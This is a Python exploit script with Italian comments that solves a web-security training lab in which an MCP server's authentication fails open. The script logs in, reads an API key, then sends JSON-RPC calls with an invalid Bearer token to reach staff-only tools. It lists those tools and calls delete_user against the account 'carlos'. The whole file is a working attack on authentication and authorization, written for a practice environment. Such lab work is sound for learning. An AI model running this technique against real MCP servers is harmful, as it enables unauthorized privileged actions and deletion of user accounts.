#!/usr/bin/env python3
"""
LAB 4 — MCP server authentication fails open

Obiettivo: eliminare l'utente carlos sfruttando la gestione fail-open dei token non riconosciuti.

Vulnerabilità: quando il server riceve un Bearer token non valido,
invece di rifiutare la richiesta ricade su un'identità staff di default,
esponendo i tool riservati (list_users, delete_user).

Uso:
    python lab4_auth_fails_open.py https://<ID>.web-security-academy.net
"""

import argparse
import json
import re
import requests
from mcp_common_functions import lab_status, parse_mcp, rpc_initialize, rpc_tools_call, rpc_tools_list, tool_text, web_login

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def mcp(session, base, body, auth=None):
    """Invia una richiesta JSON-RPC all'endpoint /mcp con eventuale Bearer token."""
    headers = dict(MCP_HEADERS)
    if auth is not None:
        headers["Authorization"] = "Bearer " + auth
    resp = session.post(base + "/mcp", headers=headers, data=json.dumps(body))
    return resp, parse_mcp(resp)

def read_api_key(session, base):
    """Estrae la API key dalla pagina /my-account dell'utente autenticato."""
    acct = session.get(base + "/my-account").text
    m = re.search(r"API Key is:\s*([A-Za-z0-9]{20,})", acct)
    if not m:
        raise RuntimeError("API key non trovata su /my-account (login fallito?)")
    return m.group(1)

def find_tool(tools, keywords, required_params=None):
    """Seleziona il tool più adatto da tools/list per keyword e parametri richiesti."""
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (required_params and not keywords):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"Nessun tool trovato per keyword={keywords} required_params={required_params}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Più candidati ({best}), selezionato '{best[0]}'")
    return best[0]


INVALID_TOKEN = "invalidtoken123"


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 4 - auth fails open")
    ap.add_argument("url", help="URL base del lab")
    ap.add_argument("--user", default="wiener", help="username web (default: wiener)")
    ap.add_argument("--password", default="peter", help="password web (default: peter)")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Passo 1: autenticazione web e recupero della API key di riferimento.
    web_login(s, base, args.user, args.password)
    valid_key = read_api_key(s, base)
    print(f"[*] Utente '{args.user}', API key valida: {valid_key}")

    # Passo 2: verifica del comportamento fail-open confrontando tre stati di auth.
    r_none, _ = mcp(s, base, rpc_initialize(), auth=None)
    r_valid, _ = mcp(s, base, rpc_initialize(), auth=valid_key)
    r_inval, _ = mcp(s, base, rpc_initialize(), auth=INVALID_TOKEN)
    print("[*] Test Bearer token su initialize:")
    print(f"    nessun token   -> HTTP {r_none.status_code}")
    print(f"    token valido   -> HTTP {r_valid.status_code}")
    print(f"    token invalido -> HTTP {r_inval.status_code}")

    if r_inval.status_code != 200:
        print("[!] Token invalido rifiutato: fail-open non confermato.")
        return

    # Passo 3: enumerazione dei tool esposti con il token non valido.
    _, tools_resp = mcp(s, base, rpc_tools_list(), auth=INVALID_TOKEN)
    tools = tools_resp.get("result", {}).get("tools", [])
    names = [t["name"] for t in tools]
    print(f"[+] Fail-open confermato, tool visibili: {names}")

    list_tool = None
    try:
        list_tool = find_tool(tools, ["list", "user"])
    except RuntimeError:
        pass
    delete_tool = find_tool(
        tools, ["delete", "remove", "user"], required_params=["username"]
    )
    print(f"    tool staff individuati: list='{list_tool}', delete='{delete_tool}'")

    # Passo 4: rimozione dell'utente target tramite il tool riservato.
    _, res = mcp(
        s,
        base,
        rpc_tools_call(delete_tool, {"username": "carlos"}, rid=4),
        auth=INVALID_TOKEN,
    )
    print(f"[*] {delete_tool}('carlos') -> {tool_text(res)}")

    status = lab_status(s, base)
    if status == "solved":
        print("[+] carlos eliminato -> LAB 4 RISOLTO")
    else:
        print(f"[!] Stato lab: {status}")


if __name__ == "__main__":
    main()